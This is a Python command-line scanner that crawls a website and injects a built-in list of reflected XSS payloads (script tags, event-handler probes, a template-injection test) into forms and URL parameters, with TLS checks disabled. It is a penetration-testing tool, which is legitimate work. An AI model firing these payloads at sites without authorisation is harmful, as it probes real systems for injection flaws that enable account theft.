#!/usr/bin/env python3

import argparse
import requests
import sys
import os
from bs4 import BeautifulSoup
from urllib.parse import urljoin, urlparse, urlencode, parse_qs, urlunparse
from datetime import datetime
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# Default wordlists folder (relative to this script)
SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))
WORDLISTS_DIR = os.path.join(SCRIPT_DIR, "..", "wordlists")

# Built-in XSS payloads — used when no wordlist is loaded
BUILTIN_PAYLOADS = [
    '<script>alert("XSS")</script>',
    '<script>alert(1)</script>',
    '"><script>alert(1)</script>',
    "'><script>alert(1)</script>",
    '<img src=x onerror=alert(1)>',
    '<svg onload=alert(1)>',
    '"><img src=x onerror=alert(1)>',
    "' onmouseover='alert(1)",
    '" onmouseover="alert(1)',
    '<body onload=alert(1)>',
    '{{7*7}}',
    '<iframe src="javascript:alert(1)">',
    '<details open ontoggle=alert(1)>',
    '"><details open ontoggle=alert(1)>',
    "';alert(1)//",
    '"+alert(1)+"',
]


def load_xss_payloads(extra_wordlist=None):
    payloads = list(BUILTIN_PAYLOADS)

    # Load SecLists XSS payloads if available
    for fname in ["xss-jhaddix.txt", "xss-portswigger.txt", "xss-rsnake.txt"]:
        fpath = os.path.join(WORDLISTS_DIR, fname)
        if os.path.exists(fpath):
            with open(fpath, errors="ignore") as f:
                lines = [l.strip() for l in f if l.strip() and not l.startswith("#")]
                payloads.extend(lines)

    if extra_wordlist and os.path.exists(extra_wordlist):
        with open(extra_wordlist, errors="ignore") as f:
            lines = [l.strip() for l in f if l.strip()]
            payloads.extend(lines)

    # Deduplicate while preserving order
    seen = set()
    unique = []
    for p in payloads:
        if p not in seen:
            seen.add(p)
            unique.append(p)

    return unique


PAYLOADS = load_xss_payloads()


def get_arguments():
    parser = argparse.ArgumentParser(description="Scan a website for reflected XSS vulnerabilities")
    parser.add_argument("-u", "--url", dest="url", required=True,
                        help="Target URL (e.g. http://example.com)")
    parser.add_argument("--crawl", dest="crawl", action="store_true",
                        help="Crawl the site and test all discovered forms and URLs")
    parser.add_argument("--depth", dest="depth", type=int, default=2,
                        help="Crawl depth (default: 2)")
    parser.add_argument("-o", "--output", dest="output", default=None,
                        help="Save results to a file")
    parser.add_argument("--timeout", dest="timeout", type=float, default=10.0,
                        help="Request timeout in seconds (default: 10)")
    return parser.parse_args()


def get_forms(url, session, timeout):
    try:
        response = session.get(url, timeout=timeout, verify=False)
        soup = BeautifulSoup(response.content, "html.parser")
        return soup.find_all("form")
    except Exception as e:
        print(f"  [-] Could not fetch {url}: {e}")
        return []


def get_form_details(form):
    action = form.attrs.get("action", "").lower()
    method = form.attrs.get("method", "get").lower()
    inputs = []
    for tag in form.find_all(["input", "textarea", "select"]):
        input_type = tag.attrs.get("type", "text")
        input_name = tag.attrs.get("name")
        input_value = tag.attrs.get("value", "test")
        if input_name:
            inputs.append({"type": input_type, "name": input_name, "value": input_value})
    return {"action": action, "method": method, "inputs": inputs}


def is_vulnerable(response, payload):
    """Check if the payload is reflected in the response."""
    content = response.content.decode(errors="ignore")
    return payload in content


def test_form(url, form, session, timeout):
    details = get_form_details(form)
    action = details["action"]
    target_url = urljoin(url, action) if action else url
    vulnerabilities = []

    for payload in PAYLOADS:
        data = {}
        for field in details["inputs"]:
            if field["type"] in ("text", "search", "email", "password", "hidden", "textarea", ""):
                data[field["name"]] = payload
            else:
                data[field["name"]] = field["value"]

        try:
            if details["method"] == "post":
                response = session.post(target_url, data=data, timeout=timeout, verify=False)
            else:
                response = session.get(target_url, params=data, timeout=timeout, verify=False)

            if is_vulnerable(response, payload):
                vulnerabilities.append({
                    "url": target_url,
                    "method": details["method"].upper(),
                    "type": "form",
                    "payload": payload,
                })
                break  # One confirmed hit per form is enough
        except Exception:
            continue

    return vulnerabilities


def test_url_params(url, session, timeout):
    parsed = urlparse(url)
    params = parse_qs(parsed.query)
    vulnerabilities = []

    if not params:
        return []

    for param in params:
        for payload in PAYLOADS:
            test_params = {k: v[0] for k, v in params.items()}
            test_params[param] = payload
            test_url = urlunparse(parsed._replace(query=urlencode(test_params)))

            try:
                response = session.get(test_url, timeout=timeout, verify=False)
                if is_vulnerable(response, payload):
                    vulnerabilities.append({
                        "url": test_url,
                        "method": "GET",
                        "type": "url_param",
                        "param": param,
                        "payload": payload,
                    })
                    break
            except Exception:
                continue

    return vulnerabilities


def crawl(base_url, session, depth, timeout):
    visited = set()
    to_visit = {base_url}
    base_domain = urlparse(base_url).netloc

    for _ in range(depth):
        next_level = set()
        for url in to_visit:
            if url in visited:
                continue
            visited.add(url)
            try:
                response = session.get(url, timeout=timeout, verify=False)
                soup = BeautifulSoup(response.content, "html.parser")
                for tag in soup.find_all("a", href=True):
                    link = urljoin(url, tag["href"])
                    parsed = urlparse(link)
                    if parsed.netloc == base_domain and link not in visited:
                        next_level.add(link)
            except Exception:
                continue
        to_visit = next_level

    return visited


if __name__ == "__main__":
    options = get_arguments()

    session = requests.Session()
    session.headers["User-Agent"] = "Mozilla/5.0"

    print(f"\n{'='*60}")
    print(f"  XSS Scanner")
    print(f"  Target  : {options.url}")
    print(f"  Started : {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
    print(f"{'='*60}\n")

    all_vulnerabilities = []
    urls_to_test = {options.url}

    if options.crawl:
        print(f"[*] Crawling {options.url} (depth={options.depth})...")
        urls_to_test = crawl(options.url, session, options.depth, options.timeout)
        print(f"[*] Found {len(urls_to_test)} URL(s) to test.\n")

    for url in urls_to_test:
        print(f"[*] Testing: {url}")

        # Test URL parameters
        param_vulns = test_url_params(url, session, options.timeout)
        for v in param_vulns:
            print(f"  [!] VULNERABLE (GET param): {v['param']}")
            print(f"      Payload : {v['payload']}")
            print(f"      URL     : {v['url']}")
        all_vulnerabilities.extend(param_vulns)

        # Test forms
        forms = get_forms(url, session, options.timeout)
        for form in forms:
            form_vulns = test_form(url, form, session, options.timeout)
            for v in form_vulns:
                print(f"  [!] VULNERABLE (form {v['method']}): {v['url']}")
                print(f"      Payload : {v['payload']}")
            all_vulnerabilities.extend(form_vulns)

    print(f"\n{'='*60}")
    print(f"  Scan complete.")
    print(f"  {len(all_vulnerabilities)} vulnerability(s) found.")
    print(f"  Finished: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
    print(f"{'='*60}\n")

    if options.output and all_vulnerabilities:
        with open(options.output, "w") as f:
            for v in all_vulnerabilities:
                f.write(str(v) + "\n")
        print(f"[+] Results saved to {options.output}")
